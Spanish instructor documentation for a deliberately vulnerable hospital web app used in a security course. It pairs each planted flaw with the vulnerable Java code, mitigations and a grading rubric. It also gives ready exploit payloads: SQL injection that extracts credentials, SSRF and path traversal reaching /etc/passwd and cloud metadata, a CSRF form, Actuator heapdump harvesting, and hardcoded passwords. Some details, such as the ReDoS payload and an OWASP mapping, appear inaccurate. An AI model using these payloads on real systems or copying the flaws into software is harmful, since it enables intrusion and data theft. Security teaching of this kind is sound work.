# Documentación de vulnerabilidades (para profesor)

Este documento detalla todas las vulnerabilidades intencionales implementadas en la aplicación New Stafford Hospital. Está destinado a profesores y facilitadores del curso para entender cada vulnerabilidad, su ubicación, explotación y evaluación.

## Clasificación de vulnerabilidades

| ID | Vulnerabilidad | Categoría OWASP | Dificultad | Impacto | CVSS |
|----|----------------|-----------------|------------|---------|------|
| VULN-001 | SQL Injection | A03:2021-Injection | Media | Alto | 8.5 |
| VULN-002 | IDOR (Medical Records) | A01:2021-Broken Access Control | Baja | Alto | 7.4 |
| VULN-003 | IDOR (Invoices) | A01:2021-Broken Access Control | Baja | Alto | 7.4 |
| VULN-004 | Falta de autorización (Admin) | A01:2021-Broken Access Control | Baja | Crítico | 9.0 |
| VULN-005 | Bypass de pago | A01:2021-Broken Access Control | Media | Alto | 8.0 |
| VULN-006 | CSRF deshabilitado | A01:2021-Broken Access Control | Baja | Medio | 6.5 |
| VULN-007 | SSRF | A10:2021-Server-Side Request Forgery | Alta | Crítico | 9.5 |
| VULN-008 | Path Traversal | A01:2021-Broken Access Control | Media | Alto | 8.3 |
| VULN-009 | Credenciales hardcodeadas | A07:2021-Identification & Auth Failures | Baja | Crítico | 9.0 |
| VULN-010 | Logging excesivo | A09:2021-Security Logging Failures | Baja | Alto | 7.8 |
| VULN-011 | Spring Boot Actuator expuesto | A05:2021-Security Misconfiguration | Media | Crítico | 9.5 |
| VULN-012 | CORS abierto | A07:2021-Security Misconfiguration | Baja | Medio | 5.0 |
| VULN-013 | Dependencias vulnerables | A06:2021-Vulnerable Components | Alta | Alto | 8.0 |
| VULN-014 | ReDoS (Regular Expression DoS) | A03:2021-Injection | Media | Alto | 7.5 |

## Detalles por vulnerabilidad

---

### VULN-001: SQL Injection en búsqueda de pacientes

#### Descripción
El endpoint de búsqueda de pacientes concatena directamente el parámetro de búsqueda en una consulta SQL sin sanitización, permitiendo inyección SQL.

#### Ubicación
- **Clase**: `PatientController.java`
- **Método**: `searchPatients(String query)`
- **Endpoint**: `GET /patients/search?query=`
- **Archivo**: `src/main/java/com/hospital/stafford/controller/PatientController.java`

#### Código vulnerable
```java
@GetMapping("/patients/search")
public String searchPatients(@RequestParam String query, Model model) {
    // VULNERABLE: Concatenación directa en SQL
    String sql = "SELECT * FROM patients WHERE first_name LIKE '%" + query + 
                 "%' OR last_name LIKE '%" + query + "%' OR ssn LIKE '%" + query + "%'";
    List<Patient> patients = entityManager.createNativeQuery(sql, Patient.class).getResultList();
    model.addAttribute("patients", patients);
    return "patients/list";
}
```

#### Explotación
```bash
# Extraer todos los pacientes
/patients/search?query=' OR '1'='1' --

# Extraer credenciales de usuarios
/patients/search?query=' UNION SELECT null,username,password,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null FROM users --

# Extraer estructura de base de datos
/patients/search?query=' UNION SELECT null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null,null FROM information_schema.tables --
```

#### Impacto
- **Confidencialidad**: Exposición completa de datos de pacientes (SSN, diagnósticos)
- **Integridad**: Posible modificación o eliminación de datos
- **Disponibilidad**: Posible DoS mediante queries pesadas

#### Mitigación sugerida
- Usar Spring Data JPA con queries parametrizadas
- Usar `@Query` con parámetros nombrados
- Validar y sanitizar entrada del usuario

#### Detección esperada
- Herramientas: sqlmap, Burp Suite Scanner, manual testing
- Tiempo estimado: 15-30 minutos para estudiantes intermedios

---

### VULN-002: IDOR en historiales médicos

#### Descripción
El endpoint de visualización de historiales médicos no verifica que el usuario autenticado sea propietario del registro, permitiendo acceder a historiales de otros pacientes.

#### Ubicación
- **Clase**: `MedicalRecordController.java`
- **Método**: `viewMedicalRecord(Long id)`
- **Endpoint**: `GET /medical-records/{id}`
- **Archivo**: `src/main/java/com/hospital/stafford/controller/MedicalRecordController.java`

#### Código vulnerable
```java
@GetMapping("/medical-records/{id}")
public String viewMedicalRecord(@PathVariable Long id, Model model) {
    // VULNERABLE: No verifica propiedad del registro
    MedicalRecord record = medicalRecordRepository.findById(id).orElseThrow();
    model.addAttribute("record", record);
    return "patients/medical-record";
}
```

#### Explotación
```bash
# Iterar IDs secuenciales
/medical-records/1
/medical-records/2
/medical-records/3
...
/medical-records/100

# Script automatizado
for i in {1..100}; do curl -s "http://localhost:8080/medical-records/$i" | grep -i "diagnosis"; done
```

#### Impacto
- **Confidencialidad**: Exposición de diagnósticos sensibles (VIH, cáncer, trastornos mentales)
- **Legal**: Violación de HIPAA (en contexto real)
- **Privacidad**: Violación grave de privacidad de pacientes

#### Mitigación sugerida
- Verificar que el usuario autenticado tiene permiso para acceder al recurso
- Usar control de acceso a nivel de objeto (Object Level Access Control)
- Implementar políticas de autorización granulares

#### Detección esperada
- Técnica: Enumeración de IDs secuenciales
- Tiempo estimado: 5-10 minutos

---

### VULN-003: IDOR en facturas

Similar a VULN-002 pero para facturas.

#### Ubicación
- **Clase**: `InvoiceController.java`
- **Endpoint**: `GET /invoices/{id}`
- **Explotación**: `/invoices/1`, `/invoices/2`, etc.

---

### VULN-004: Falta de autorización en panel admin

#### Descripción
El panel de administración es accesible por cualquier usuario autenticado, sin verificar el rol ADMIN.

#### Ubicación
- **Clase**: `AdminController.java`
- **Endpoint**: `GET /admin/dashboard`, `GET /admin/users`, etc.
- **Archivo**: `src/main/java/com/hospital/stafford/controller/AdminController.java`

#### Código vulnerable
```java
@GetMapping("/admin/dashboard")
public String adminDashboard(Model model) {
    // VULNERABLE: Sin verificación de rol
    List<User> users = userRepository.findAll();
    model.addAttribute("users", users);
    return "admin/dashboard";
}
```

#### Explotación
```bash
# Acceder como paciente normal
1. Login como patient1:patient123
2. Navegar a /admin/dashboard
3. Ver todos los usuarios del sistema
```

#### Impacto
- **Confidencialidad**: Exposición de todos los usuarios y sus datos
- **Integridad**: Posible escalada de privilegios
- **Administración**: Control completo del sistema

#### Mitigación sugerida
- Usar `@PreAuthorize("hasRole('ADMIN')")`
- Configurar Spring Security para restringir por roles
- Verificar roles en cada endpoint administrativo

---

### VULN-005: Bypass de pago en facturas

#### Descripción
El endpoint de pago de facturas acepta un parámetro `paid=true` que marca la factura como pagada sin verificación real de pago.

#### Ubicación
- **Clase**: `InvoiceController.java`
- **Método**: `payInvoice(Long id, Boolean paid)`
- **Endpoint**: `POST /invoices/pay/{id}?paid=true`

#### Código vulnerable
```java
@PostMapping("/invoices/pay/{id}")
public String payInvoice(@PathVariable Long id, @RequestParam(required = false) Boolean paid) {
    Invoice invoice = invoiceRepository.findById(id).orElseThrow();
    if (paid != null && paid) {
        // VULNERABLE: Marcar como pagado sin verificación real
        invoice.setPaid(true);
        invoice.setPaymentDate(LocalDate.now());
    }
    invoiceRepository.save(invoice);
    return "redirect:/invoices/" + id;
}
```

#### Explotación
```bash
# Marcar factura 42 como pagada sin pagar
POST /invoices/pay/42?paid=true

# Usar curl
curl -X POST "http://localhost:8080/invoices/pay/42?paid=true" \
  -H "Cookie: JSESSIONID=..."
```

#### Impacto
- **Integridad financiera**: Facturas marcadas como pagadas sin serlo
- **Pérdida económica**: En contexto real, pérdida de ingresos
- **Auditoría**: Registros financieros incorrectos

---

### VULN-006: CSRF deshabilitado

#### Descripción
Spring Security tiene CSRF protection deshabilitado globalmente.

#### Ubicación
- **Clase**: `SecurityConfig.java`
- **Configuración**: `http.csrf().disable()`
- **Archivo**: `src/main/java/com/hospital/stafford/config/SecurityConfig.java`

#### Impacto
- **Integridad**: Ataques CSRF pueden realizar acciones en nombre del usuario
- **Ejemplo**: Cancelar citas, modificar datos, cambiar contraseñas

#### Explotación
```html
<!-- Página maliciosa -->
<form action="http://localhost:8080/appointments/cancel/15" method="POST">
    <input type="submit" value="Ganar premio">
</form>
<script>document.forms[0].submit();</script>
```

---

### VULN-007: SSRF en endpoint /api/fetch

#### Descripción
El endpoint `/api/fetch` realiza requests HTTP a URLs arbitrarias sin validación.

#### Ubicación
- **Clase**: `ApiController.java`
- **Endpoint**: `GET /api/fetch?url=`
- **Archivo**: `src/main/java/com/hospital/stafford/controller/ApiController.java`

#### Código vulnerable
```java
@GetMapping("/api/fetch")
public String fetchUrl(@RequestParam String url) {
    // VULNERABLE: SSRF - request a URL arbitraria
    RestTemplate restTemplate = new RestTemplate();
    return restTemplate.getForObject(url, String.class);
}
```

#### Explotación
```bash
# Acceder a metadatos de cloud (si estuviera en AWS)
/api/fetch?url=http://169.254.169.254/latest/meta-data/

# Acceder a Actuator internamente
/api/fetch?url=http://localhost:8080/actuator/env

# Leer archivos locales (file://)
/api/fetch?url=file:///etc/passwd
/api/fetch?url=file:///c:/windows/system32/drivers/etc/hosts
```

#### Impacto
- **Confidencialidad**: Acceso a servicios internos, metadatos, archivos
- **Integridad**: Potencial para atacar servicios internos
- **Alcance**: Pivoting a redes internas

---

### VULN-008: Path Traversal en exportación

#### Descripción
El endpoint `/export` lee archivos sin validar el path, permitiendo traversing de directorios.

#### Ubicación
- **Clase**: `ApiController.java`
- **Endpoint**: `GET /export?file=`
- **Archivo**: `src/main/java/com/hospital/stafford/controller/ApiController.java`

#### Código vulnerable
```java
@GetMapping("/export")
public ResponseEntity<Resource> exportFile(@RequestParam String file) {
    // VULNERABLE: Path traversal
    Path filePath = Paths.get("exports/" + file);
    Resource resource = new FileSystemResource(filePath);
    return ResponseEntity.ok().body(resource);
}
```

#### Explotación
```bash
# Leer archivos del sistema
/export?file=../../../etc/passwd
/export?file=../../application.properties
/export?file=../../../../../../../../windows/win.ini
```

---

### VULN-009: Credenciales hardcodeadas

#### Descripción
Credenciales de administrador y debug hardcodeadas en múltiples ubicaciones.

#### Ubicaciones
1. **SecurityConfig.java**: `ADMIN_USERNAME`, `ADMIN_PASSWORD`
2. **UserService.java**: Usuario debug `debug:debug123`
3. **application.properties**: `app.admin.username`, `app.admin.password`
4. **data.sql**: Inserciones con contraseñas en texto plano

#### Código vulnerable
```java
// SecurityConfig.java
private static final String ADMIN_USERNAME = "admin";
private static final String ADMIN_PASSWORD = "SuperSecretAdmin123!";

// UserService.java
if ("debug".equals(username) && "debug123".equals(password)) {
    return createDebugUser();
}
```

#### Impacto
- **Autenticación**: Bypass completo de autenticación
- **Acceso no autorizado**: Cualquiera con conocimiento de credenciales puede acceder
- **Imposibilidad de rotación**: Credenciales no se pueden cambiar sin recompilar

#### Explotación
```bash
# Usar credenciales hardcodeadas
Username: admin
Password: SuperSecretAdmin123!

# Usar usuario debug
Username: debug
Password: debug123
```

---

### VULN-010: Logging excesivo con datos sensibles

#### Descripción
Configuración de logging en nivel DEBUG que muestra datos sensibles en logs.

#### Ubicación
- **Archivo**: `src/main/resources/application.properties`
- **Configuración**: 
  ```properties
  logging.level.root=DEBUG
  logging.level.org.hibernate.SQL=DEBUG
  logging.level.org.hibernate.type.descriptor.sql.BasicBinder=TRACE
  ```

#### Impacto
- **Confidencialidad**: Queries SQL con datos sensibles aparecen en logs
- **Credenciales**: Contraseñas en texto plano en logs
- **Diagnósticos**: Información médica sensible en logs

#### Explotación
```bash
# Monitorear logs de la aplicación
tail -f logs/hospital.log

# Buscar datos sensibles
grep -i "ssn\|diagnosis\|password\|credit" logs/hospital.log
```

---

### VULN-011: Spring Boot Actuator expuesto sin autenticación

#### Descripción
Todos los endpoints de Spring Boot Actuator están expuestos sin autenticación.

#### Ubicación
- **Archivo**: `src/main/resources/application.properties`
- **Configuración**: 
  ```properties
  management.endpoints.web.exposure.include=*
  management.endpoint.env.enabled=true
  management.endpoint.heapdump.enabled=true
  ```

#### Endpoints expuestos
- `/actuator/env` - Variables de entorno y configuración (¡con credenciales!)
- `/actuator/heapdump` - Dump de memoria JVM (puede contener datos sensibles en memoria)
- `/actuator/mappings` - Todos los endpoints de la aplicación
- `/actuator/loggers` - Modificar niveles de logging en tiempo real
- `/actuator/threaddump` - Estado de threads
- `/actuator/metrics` - Métricas del sistema

#### Explotación
```bash
# Extraer configuración con credenciales
curl http://localhost:8080/actuator/env | jq '.propertySources[].property[] | select(.value | contains("password"))'

# Descargar heap dump y buscar datos sensibles
curl -o heapdump.hprof http://localhost:8080/actuator/heapdump
strings heapdump.hprof | grep -i "password\|ssn\|diagnosis"

# Modificar logging para ver más datos
curl -X POST http://localhost:8080/actuator/loggers/com.hospital.stafford \
  -H "Content-Type: application/json" \
  -d '{"configuredLevel": "TRACE"}'
```

#### Impacto
- **Confidencialidad total**: Acceso a toda la configuración, memoria, métricas
- **Denegación de servicio**: Heap dumps grandes pueden consumir recursos
- **Reconocimiento**: Mapeo completo de la aplicación

---

### VULN-012: CORS abierto globalmente

#### Descripción
Configuración CORS permite cualquier origen, método y header.

#### Ubicación
- **Clase**: `WebConfig.java`
- **Archivo**: `src/main/java/com/hospital/stafford/config/WebConfig.java`

#### Código vulnerable
```java
@Bean
public CorsConfigurationSource corsConfigurationSource() {
    CorsConfiguration configuration = new CorsConfiguration();
    configuration.setAllowedOrigins(Arrays.asList("*"));  // VULNERABLE: Cualquier origen
    configuration.setAllowedMethods(Arrays.asList("*"));  // VULNERABLE: Cualquier método
    configuration.setAllowedHeaders(Arrays.asList("*"));  // VULNERABLE: Cualquier header
    // ...
}
```

#### Impacto
- **Cross-origin attacks**: Ataques desde cualquier dominio
- **CSRF facilitado**: Aunque CSRF está deshabilitado, CORS abierto empeora

---

### VULN-013: Dependencias vulnerables

#### Descripción
Dependencias con CVEs conocidas incluidas intencionalmente.

#### Ubicación
- **Archivo**: `pom.xml`

#### Dependencias vulnerables
```xml
<dependency>
    <groupId>commons-fileupload</groupId>
    <artifactId>commons-fileupload</artifactId>
    <version>1.3.3</version> <!-- CVE-2016-1000031 -->
</dependency>
<dependency>
    <groupId>com.fasterxml.jackson.core</groupId>
    <artifactId>jackson-databind</artifactId>
    <version>2.9.8</version> <!-- Múltiples CVEs: CVE-2020-8840, etc. -->
</dependency>
```

#### Impacto
- **Explotación de CVEs**: Vulnerabilidades conocidas explotables
- **Denegación de servicio**: Algunas CVEs permiten DoS
- **Ejecución remota de código**: Dependiendo de la CVE

---

## Evaluación de estudiantes

### Rúbrica sugerida

| Categoría | Puntos | Criterios |
|-----------|--------|-----------|
| **Identificación** | 30 | Número y tipo de vulnerabilidades identificadas |
| **Documentación** | 20 | Calidad del reporte, pasos de reproducción |
| **Explotación** | 30 | Demostración práctica de explotación |
| **Impacto** | 10 | Análisis correcto del impacto |
| **Mitigación** | 10 | Sugerencias apropiadas de mitigación |
| **Total** | 100 | |

### Niveles de desempeño

#### Excelente (90-100 puntos)
- Identifica 10+ vulnerabilidades
- Explota exitosamente vulnerabilidades complejas (SQLi, SSRF, Actuator)
- Documentación clara y profesional
- Sugerencias de mitigación específicas y apropiadas

#### Bueno (70-89 puntos)
- Identifica 6-9 vulnerabilidades  
- Explota vulnerabilidades básicas y algunas intermedias
- Documentación adecuada
- Sugerencias de mitigación generales

#### Suficiente (50-69 puntos)
- Identifica 3-5 vulnerabilidades básicas
- Demuestra explotación básica
- Documentación mínima

#### Insuficiente (<50 puntos)
- Identifica menos de 3 vulnerabilidades
- No demuestra explotación práctica
- Documentación incompleta

### Puntos extra
- **Scripts de automatización**: +5 puntos
- **Análisis de heap dump**: +10 puntos
- **Explotación de CVEs en dependencias**: +10 puntos
- **Reporte profesional con CVSS**: +5 puntos

---

## Consideraciones pedagógicas

### Orden recomendado de enseñanza
1. **Semana 1**: IDOR, credenciales hardcodeadas, CSRF - vulnerabilidades básicas
2. **Semana 2**: SQL Injection, Path Traversal, Bypass de pago - intermedias
3. **Semana 3**: SSRF, Actuator expuesto, Logging excesivo - avanzadas
4. **Semana 4**: Dependencias vulnerables, análisis de heap dump - expertas

### Herramientas recomendadas
- **Burp Suite Community**: Para testing general
- **sqlmap**: Para SQL Injection automatizada
- **curl**: Para explotación manual
- **jq**: Para procesar JSON de Actuator
- **strings/grep**: Para análisis de heap dump

### Escenarios de laboratorio

#### Laboratorio 1: Acceso no autorizado
- Objetivo: Explotar IDOR y falta de autorización
- Tiempo: 1-2 horas
- Entregable: Reporte con capturas de pantalla

#### Laboratorio 2: Inyección y traversal
- Objetivo: SQL Injection y Path Traversal
- Tiempo: 2-3 horas
- Entregable: Scripts de explotación

#### Laboratorio 3: Actuator y memoria
- Objetivo: Explotar Actuator y analizar heap dump
- Tiempo: 3-4 horas
- Entregable: Análisis de datos sensibles encontrados

#### Laboratorio final: Assessment completo
- Objetivo: Assessment completo de seguridad
- Tiempo: 8-10 horas
- Entregable: Reporte profesional de seguridad

---

## Notas para el profesor

### Configuración del entorno
1. **Aislamiento**: Ejecutar en red aislada o localhost solamente
2. **Monitoreo**: Usar Wireshark o tcpdump para ver tráfico de estudiantes
3. **Backup**: Tener snapshot de máquina virtual para resetear
4. **Logs**: Revisar logs de la aplicación para ver actividad de estudiantes

### Seguridad del laboratorio
- **NUNCA** conectar a Internet
- **NUNCA** usar datos reales de pacientes
- **NUNCA** usar en producción
- **SIEMPRE** informar a estudiantes que es entorno controlado

### Personalización
Puedes modificar:
- Credenciales hardcodeadas (en SecurityConfig.java y application.properties)
- Datos sensibles en data.sql
- Nivel de logging en application.properties
- Endpoints expuestos de Actuator

### Soporte técnico
- **Problemas de compilación**: Verificar Java 17 y Maven 3.6+
- **Problemas de ejecución**: Verificar puerto 8080 disponible
- **Problemas de base de datos**: Verificar H2 console en /h2-console

---

### VULN-014: ReDoS (Regular Expression Denial of Service)

#### Descripción
La validación de números de seguridad social (SSN) usa un regex vulnerable con backtracking exponencial, permitiendo Denial of Service mediante entrada cuidadosamente construida.

#### Ubicación
- **Clase**: `ValidationService.java`
- **Método**: `validateSSNVulnerable(String ssn)`
- **Endpoint**: `POST /validation/ssn/check`
- **Archivo**: `src/main/java/com/hospital/stafford/service/ValidationService.java`

#### Código vulnerable
```java
// Regex vulnerable con backtracking exponencial
private static final String VULNERABLE_SSN_REGEX = "^(\\d+){1,20}-(\\d+){1,20}-(\\d+){1,20}$";
private static final Pattern VULNERABLE_SSN_PATTERN = Pattern.compile(VULNERABLE_SSN_REGEX);

public boolean validateSSNVulnerable(String ssn) {
    if (ssn == null || ssn.trim().isEmpty()) {
        return false;
    }
    
    // VULNERABLE: Uso del regex con backtracking exponencial
    Matcher matcher = VULNERABLE_SSN_PATTERN.matcher(ssn.trim());
    return matcher.matches();
}
```

#### Explotación
1. **Payload de ataque**: `11111111111111111111-22222222222222222222-33333333333333333333` (20+ dígitos por segmento)
2. **Efecto**: Backtracking exponencial, consumo de CPU al 100%
3. **Resultado**: Denial of Service, posible StackOverflowError

#### Impacto
- **Confidencialidad**: No afectada
- **Integridad**: No afectada
- **Disponibilidad**: ALTA - Denial of Service completo
- **CVSS**: 7.5 (High)

#### Mitigación
1. **Regex seguro**: `^\\d{3}-\\d{2}-\\d{4}$` (determinístico, sin backtracking)
2. **Limitar longitud**: Máximo 11 caracteres para SSN
3. **Timeout**: Implementar límite de tiempo para validación
4. **Librerías seguras**: Usar validadores probados

#### Ubicación de mitigación
- **Clase**: `ValidationService.java`
- **Método**: `validateSSNSafe(String ssn)`
- **Regex seguro**: `^\\d{3}-\\d{2}-\\d{4}$`

#### Ejercicios para estudiantes
1. **Identificación**: Encontrar el regex vulnerable
2. **Explotación**: Generar payload que cause ReDoS
3. **Medición**: Medir tiempo de validación vs longitud de entrada
4. **Mitigación**: Implementar regex seguro y límites

#### Notas para el profesor
- **Complejidad**: Media - requiere entender backtracking en regex
- **Detección**: Difícil sin pruebas de rendimiento
- **Impacto educativo**: Excelente para enseñar complejidad algorítmica
- **Relación con OWASP**: A03:2021-Injection (regex como lenguaje de inyección)

---

Esta documentación se actualizará con cada nueva versión de la aplicación. Para preguntas o sugerencias, contactar al mantenedor del proyecto.